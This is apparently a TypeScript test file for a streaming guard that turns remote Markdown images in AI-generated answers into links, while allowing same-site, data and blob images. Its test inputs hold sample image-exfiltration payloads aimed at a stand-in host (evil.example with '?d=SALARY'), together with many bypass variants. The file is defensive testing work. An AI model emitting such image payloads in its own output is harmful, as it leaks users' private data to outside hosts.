import { describe, expect, it } from "vitest";
import { AnswerImageGuard, isAllowedAnswerImageUrl, rewriteAnswerImages } from "./answer-image-guard";

// 1 文字ずつ流したときと、あらゆる 2 分割で流したときの結果。どれも一度に流したときと同じでなければならない。
function streamed(text: string) {
  const outputs = new Set<string>();
  const single = new AnswerImageGuard();
  outputs.add([...text].map((char) => single.push(char)).join("") + single.finish());
  for (let cut = 0; cut <= text.length; cut += 1) {
    const guard = new AnswerImageGuard();
    outputs.add(guard.push(text.slice(0, cut)) + guard.push(text.slice(cut)) + guard.finish());
  }
  return [...outputs];
}

describe("AnswerImageGuard", () => {
  it.each([
    ["![secret](https://evil.example/p.png?d=SALARY)", "[secret](https://evil.example/p.png?d=SALARY)"],
    ["Look: ![ ](//evil.example/q.png) done", "Look: [ ](//evil.example/q.png) done"],
    ["![logo][r]\n\n[r]: https://evil.example/ref.png?d=X", "[logo][r]\n\n[r]: https://evil.example/ref.png?d=X"],
    ["![logo]", "[logo]"],
    ['![a](<https://evil.example/x y.png> "t")', '[a](<https://evil.example/x y.png> "t")'],
    ["![nested ![x](https://e.example/a)](https://e.example/b)", "[nested [x](https://e.example/a)](https://e.example/b)"],
    ["![a `b`](https://evil.example/c)", "[a `b`](https://evil.example/c)"],
  ])("turns remote images into links at every stream boundary: %s", (text, expected) => {
    expect(streamed(text)).toEqual([expected]);
  });

  it.each([
    "![chart](/api/attachments/abc/image)",
    '![chart](/api/proposals/p1/image "preview")',
    "![x](data:image/png;base64,AAAA)",
    "![x](blob:https://notefable.app/1234)",
  ])("keeps same-site, data and blob images: %s", (text) => {
    expect(streamed(text)).toEqual([text]);
  });

  it("leaves fenced code blocks and inline code alone", () => {
    const text = "Use this:\n```markdown\n![alt](https://example.com/a.png)\n```\nor `![alt](https://example.com/b.png)` inline.\n~~~\n![x](https://example.com/c.png)\n~~~\nthen ![d](https://example.com/d.png)";
    expect(streamed(text)).toEqual([
      "Use this:\n```markdown\n![alt](https://example.com/a.png)\n```\nor `![alt](https://example.com/b.png)` inline.\n~~~\n![x](https://example.com/c.png)\n~~~\nthen [d](https://example.com/d.png)",
    ]);
  });

  it("does not treat an indented or container fence as safe code", () => {
    // リストの中の ``` は、次の項目で閉じる。その後の画像は Markdown では画像になる。
    const text = "- a\n\n  ```\n  code\n- ![x](https://evil.example/p)";
    expect(rewriteAnswerImages(text)).toBe("- a\n\n  ```\n  code\n- [x](https://evil.example/p)");
  });

  it("closes a fence on an indented closing line", () => {
    expect(rewriteAnswerImages("```\ncode\n   ```\n![x](https://evil.example/p)")).toBe("```\ncode\n   ```\n[x](https://evil.example/p)");
  });

  it("does not open a fence inside an HTML or math block", () => {
    expect(rewriteAnswerImages("<pre>\n\n```\n</pre>\n![x](https://evil.example/p)\n```")).toBe("<pre>\n\n```\n</pre>\n[x](https://evil.example/p)\n```");
    expect(rewriteAnswerImages("$$\n```\n$$\n![x](https://evil.example/p)\n```")).toBe("$$\n```\n$$\n[x](https://evil.example/p)\n```");
  });

  it("does not trust inline code that tables, math or HTML can split", () => {
    expect(rewriteAnswerImages("| `x | ![i](https://evil.example/p) | y` |")).toBe("| `x | [i](https://evil.example/p) | y` |");
    expect(rewriteAnswerImages("<http://a`> ![i](https://evil.example/p) `")).toBe("<http://a`> [i](https://evil.example/p) `");
    expect(rewriteAnswerImages("$a`b$ ![i](https://evil.example/p) `$")).toBe("$a`b$ [i](https://evil.example/p) `$");
  });

  it("does not let an unclosed or multi-line code span hide an image", () => {
    expect(rewriteAnswerImages("`a\n# ![x](https://evil.example/p) `")).toBe("`a\n# [x](https://evil.example/p) `");
  });

  it("respects escapes", () => {
    expect(rewriteAnswerImages("\\![x](https://e.example/p) and \\\\![y](https://e.example/q)")).toBe("\\![x](https://e.example/p) and \\\\[y](https://e.example/q)");
  });

  it("passes ordinary text, exclamations and Unicode through unchanged", () => {
    const text = "すごい！ Wow! [link](https://example.com) **bold** 🙂\n\n1. item!\n";
    expect(streamed(text)).toEqual([text]);
  });

  it("streams plain text without holding it back", () => {
    const guard = new AnswerImageGuard();
    expect(guard.push("Hello there")).toBe("Hello there");
    expect(guard.push(" wow!")).toBe(" wow");
    expect(guard.push(" ok")).toBe("! ok");
    // 外のサイトの URL と分かった時点で、閉じるのを待たずに流す。
    expect(guard.push(" ![a](ht")).toBe(" [a](ht");
    expect(guard.finish()).toBe("");
  });

  it("gives up waiting on a very long unfinished construct", () => {
    const text = `![${"a".repeat(5000)}`;
    const guard = new AnswerImageGuard();
    const out = guard.push(text) + guard.finish();
    expect(out).toBe(text.slice(1));
  });
});

describe("isAllowedAnswerImageUrl", () => {
  it.each([
    ["/api/attachments/a/image", true],
    ["DATA:image/png;base64,AA", true],
    ["blob:https://x/1", true],
    ["//evil.example/a.png", false],
    ["https://evil.example/a.png", false],
    ["/apix/a.png", false],
    ["data:text/html,hi", false],
  ])("%s → %s", (url, allowed) => {
    expect(isAllowedAnswerImageUrl(url)).toBe(allowed);
  });
});
